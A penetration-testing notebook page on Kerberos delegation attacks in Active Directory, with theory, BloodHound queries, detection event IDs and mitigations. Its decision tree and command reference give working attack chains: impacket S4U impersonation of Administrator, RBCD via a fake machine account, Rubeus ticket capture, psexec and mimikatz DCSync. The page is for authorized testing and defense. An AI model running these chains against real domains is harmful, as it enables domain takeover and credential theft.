# Active Directory Delegation Attacks

Deep-dive into the three Kerberos delegation types in Active Directory: Unconstrained, Constrained, and Resource-Based Constrained Delegation (RBCD). Covers theory, enumeration, exploitation, tools, and defenses.

> **Public notebook:** Use placeholders only. Replace `<DOMAIN>` with the full domain name (for example `<DOMAIN>.<TLD>`). Authorized testing and labs only.

---

## 1. Kerberos Delegation — Core Concepts

### What Is Kerberos Delegation?

Delegation lets a service impersonate a user and access other resources for that user.

- **Example:** a user logs in to a web server. The web server must query SQL Server as that user. Delegation lets the web server use the user's identity to reach SQL.
- **Without delegation:** the web server can only connect to SQL as itself (its machine account).
- **With delegation:** the web server gets the user's ticket and presents it to SQL. SQL sees the request as the user.
- **Risk:** if an attacker compromises a server with delegation, the attacker can impersonate users (including Domain Admins) and reach every service that server trusts.

### Kerberos Ticket Types

| Ticket | Issued by | Purpose | Notes |
|---|---|---|---|
| TGT (Ticket Granting Ticket) | KDC (`AS-REQ` / `AS-REP`) | Proves identity to the KDC | Used to request service tickets; 10 hours by default; most valuable |
| TGS (Ticket Granting Service) | KDC (`TGS-REQ` / `TGS-REP`) | Access to one specific service | Contains the PAC (Privilege Attribute Certificate = group memberships) |

**Forwardable flag:** a TGT or TGS can be marked as forwardable. This lets a delegation service forward the ticket on the user's behalf. This is the core mechanism that delegation abuse uses.

### S4U Extensions

| Extension | Meaning |
|---|---|
| S4U2Self | A service gets a TGS for any user **to itself**. No password or TGT of the target user is needed. It creates an "impersonated" service ticket. |
| S4U2Proxy | A service uses the S4U2Self ticket to get a TGS to **another** service for that user. Classic Constrained Delegation requires a forwardable S4U2Self ticket; RBCD is an exception and can still succeed with a non-forwardable S4U2Self ticket. |

```text
Attacker (compromised account with delegation)
  → S4U2Self: "Give me a TGS for Administrator TO me"
  → S4U2Proxy: "Use that ticket to get me a TGS to cifs/<DC_HOST>"
  → Present the TGS to <DC_HOST> → access as Administrator
```

---

## 2. Delegation Types — Overview

| Feature | Unconstrained | Constrained | RBCD |
|---|---|---|---|
| Introduced | Windows 2000 | Windows 2003 | Windows 2012 |
| Who controls it | Admin on the service | Admin on the service | Admin on the resource (target) |
| Scope | Any service | Specific SPNs only | Set by the target |
| Ticket stored | Full TGT | No (uses S4U) | No (uses S4U) |
| Requires Domain Admin to set | Yes | Yes | No (write access to `msDS-AllowedToActOnBehalfOfOtherIdentity`, e.g. `GenericWrite`) |
| Attack prerequisite | Compromise the server | Compromise the account | Write access on the computer object |
| S4U used | No | S4U2Self + S4U2Proxy | S4U2Self + S4U2Proxy |
| AD attribute | `userAccountControl` flag | `msDS-AllowedToDelegateTo` | `msDS-AllowedToActOnBehalfOfOtherIdentity` |
| Danger level | Critical | High | Critical |

Details:

- **Unconstrained:** the server can impersonate users to any service in the domain. It receives and stores the user's full TGT. Set by `userAccountControl = TRUSTED_FOR_DELEGATION`. `msDS-AllowedToDelegateTo` is not set.
- **Constrained:** the server can impersonate users only to specific SPNs in `msDS-AllowedToDelegateTo`. Uses S4U2Self + S4U2Proxy. Two modes: Kerberos only (needs a forwardable ticket) and Protocol Transition (any auth type can still delegate).
- **RBCD:** the control sits on the target. The target says which accounts can delegate to it. Attribute: `msDS-AllowedToActOnBehalfOfOtherIdentity`. Often attacker-writable.

---


## Delegation Attack Pages

| Category | Covered Techniques | Page |
|---|---|---|
| **Unconstrained & Constrained** | Unconstrained Delegation, Constrained Delegation, S4U2Self/S4U2Proxy | [Unconstrained & Constrained Delegation](delegation-unconstrained-constrained.md) |
| **RBCD & MAQ Chain** | Resource-Based Constrained Delegation (RBCD), Machine Account Quota | [Resource-Based Constrained Delegation (RBCD)](delegation-rbcd.md) |

## 8. BloodHound — Finding Delegation Paths

| Edge | Meaning |
|---|---|
| `AllowedToDelegate` | Constrained delegation (account → SPN) |
| `AllowedToAct` | RBCD (who can delegate to the computer) |
| `GenericWrite` | Can set RBCD on this computer |
| `GenericAll` | Full control, so can set RBCD |
| `WriteDACL` | Give yourself `GenericWrite`, then RBCD |
| `WriteOwner` | Take ownership, then `WriteDACL`, then `GenericWrite`, then RBCD |

Workflow:

1. Import BloodHound data (`bloodhound-python -c all`).
2. Mark compromised accounts as Owned.
3. Open **Analysis → Shortest Paths to Domain Admins**.
4. Look for delegation edges.
5. Right-click an edge → **Help** for example commands.

```cypher
// All unconstrained delegation non-DC computers
MATCH (c:Computer {unconstraineddelegation:true})
WHERE NOT c.name STARTS WITH "DC"
RETURN c.name, c.operatingsystem

// All constrained delegation paths
MATCH p=(a)-[:AllowedToDelegate]->(b)
RETURN a.name, b.name

// RBCD opportunities from owned accounts
MATCH p=(u:User {owned:true})-[:GenericWrite|GenericAll]->(c:Computer)
RETURN u.name, c.name

// Full RBCD chain to a target
MATCH p=(u:User {owned:true})-[:GenericWrite|GenericAll]->(c:Computer)-[:AllowedToAct]->(target)
RETURN p

// Computers that can delegate to a DC
MATCH (c:Computer)-[:AllowedToDelegate]->(t)
WHERE t.name CONTAINS "DC"
RETURN c.name, t.name

// Shortest delegation paths from owned nodes to high-value targets
MATCH p=shortestPath((owned {owned:true})-[*1..5]->(hvt:Computer))
WHERE ANY(r IN relationships(p) WHERE type(r) IN ['AllowedToDelegate','AllowedToAct','GenericWrite'])
RETURN p LIMIT 10
```

---

## 9. Detection & Defense

### Detection

| Technique | Event ID | Indicator |
|---|---|---|
| Unconstrained | 4769 | Service ticket request with the forwardable flag (`0x40810010`) from a non-DC server |
| Unconstrained | 4742 | Computer account changed; `TRUSTED_FOR_DELEGATION` flag added to UAC |
| Unconstrained | 4624 | High-privilege accounts logging in to non-DC servers |
| Unconstrained | RPC monitoring | Coercion attempts (`MS-RPRN`, `MS-EFSRPC`) from external IPs |
| Constrained | 4769 | TGS request with S4U2Self or S4U2Proxy for a privileged user by a service account |
| Constrained | 4648 | Explicit credential logon using a delegated ticket |
| RBCD | 4662 | Object operation on a computer object |
| RBCD | 4741 | New computer account created (MAQ abuse) |
| RBCD | 5136 | Directory object modified: `msDS-AllowedToActOnBehalfOfOtherIdentity` changed |

Alert on any change to `msDS-AllowedToActOnBehalfOfOtherIdentity`.

### Mitigations

Against unconstrained delegation:

- Do not configure unconstrained delegation on non-DC machines.
- Add privileged accounts (Domain Admin, Enterprise Admin, Schema Admin) to **Protected Users**.
- Set "Account is sensitive and cannot be delegated" on all privileged accounts.
- Disable the Print Spooler service on DCs.
- Block `MS-EFSRPC` at the firewall.
- Monitor which accounts authenticate to servers with unconstrained delegation.

Against constrained delegation:

- Audit `msDS-AllowedToDelegateTo`. Keep only the SPNs that are needed.
- Do not allow delegation to `ldap/<DC_HOST>`.
- Prefer Kerberos-only mode (Protocol Transition off).
- Add service accounts to Protected Users where possible.

Against RBCD:

- Set `ms-DS-MachineAccountQuota = 0`.

```powershell
Set-ADDomain -Identity <DOMAIN> -Replace @{'ms-DS-MachineAccountQuota'=0}
```

- Audit and reduce `GenericWrite` and `GenericAll` ACLs on computer objects.
- Monitor Event ID `5136` for changes to `msDS-AllowedToActOnBehalfOfOtherIdentity`.
- Audit RBCD settings regularly.

```powershell
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object {$_.'msDS-AllowedToActOnBehalfOfOtherIdentity' -ne $null}
```

**Protected Users group:** adding an account to Protected Users enforces:

- No Kerberos delegation (the account cannot be delegated).
- No NTLM authentication.
- 4-hour Kerberos ticket lifetime (not 10 hours).
- No DES or RC4; AES only.
- No credential caching.

Add all admin and privileged accounts to Protected Users.

---

## 10. Decision Tree — Which Attack to Use

```text
START: You have some access to the domain.
First: run impacket-findDelegation, PowerView, and BloodHound.
```

**Q1: Is any non-DC computer set to unconstrained delegation?**

- YES → Do you have SYSTEM on that computer?
  - YES → Dump tickets (`Rubeus dump`).
    - Domain Admin TGT found → use it.
    - No Domain Admin TGT → coerce DC auth (PrinterBug, PetitPotam, Coercer) → catch DC TGT → DCSync.
  - NO → Try to compromise that computer first. It is a high-value target.
- NO → Go to Q2.

**Q2: Does any account have constrained delegation?**

- YES → Do you have the account's password or hash?
  - YES → What SPN can it delegate to?
    - `cifs/<TARGET_HOST>` → file system and PsExec → SYSTEM
    - `ldap/<DC_HOST>` → DCSync → all hashes
    - `host/<TARGET_HOST>` → WMI exec → SYSTEM
    - `mssql/<TARGET_HOST>` → database access as any user
    - Run `impacket-getST -spn <SPN> -impersonate Administrator`.
  - NO → Note it and keep enumerating.
- NO → Go to Q3.

**Q3: Do you have `GenericWrite`, `GenericAll`, or `WriteDACL` on any computer?**

- YES → RBCD attack.
  - Do you control an account with an SPN?
    - YES → Set RBCD → S4U chain → SYSTEM on the target.
    - NO → Is MAQ above 0?
      - YES → Create a machine account → set RBCD → S4U → SYSTEM.
      - NO → Find another account with an SPN (check service accounts).
- NO → Go to Q4.

**Q4: Do you have any domain user account and MAQ above 0?**

- YES → Do you have `GenericWrite` on any computer?
  - YES → Create `<FAKE_COMPUTER>$` → RBCD → SYSTEM on the target.
  - NO → Enumerate ACLs more carefully. Use BloodHound.
- NO → Go to Q5.

**Q5: Do you have SYSTEM on any domain machine?**

- YES → Set RBCD on that machine. SYSTEM has write access on itself. Create `<FAKE_COMPUTER>$`, set RBCD on the current machine, get a ticket, and dump LSASS for more credentials. Repeat.
- NO TO ALL → Keep enumerating:
  - BloodHound ACL paths (`WriteDACL`, `WriteOwner`, `GenericWrite`)
  - Kerberoasting (service accounts often have delegation)
  - Passwords in AD descriptions, then re-run this tree
  - Password spraying, then re-run this tree

### Quick Command Reference

```powershell
# Unconstrained: monitor and catch a coerced DC TGT
.\Rubeus.exe monitor /interval:5 /nowrap
.\Rubeus.exe ptt /ticket:<DC_TGT_BASE64>
```

```bash
# Constrained: S4U from Linux
impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate 'Administrator' \
  -hashes :<NT_HASH> '<DOMAIN>/<SERVICE_ACCOUNT>' -dc-ip <DC_IP>
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

```bash
# RBCD: full chain from Linux
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action write \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate 'Administrator' \
  -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

```bash
# Find delegation, check MAQ, and clean up RBCD
impacket-findDelegation '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP>
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M maq
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action remove \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -action delete \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```text
# Mimikatz DCSync
lsadump::dcsync /all
```
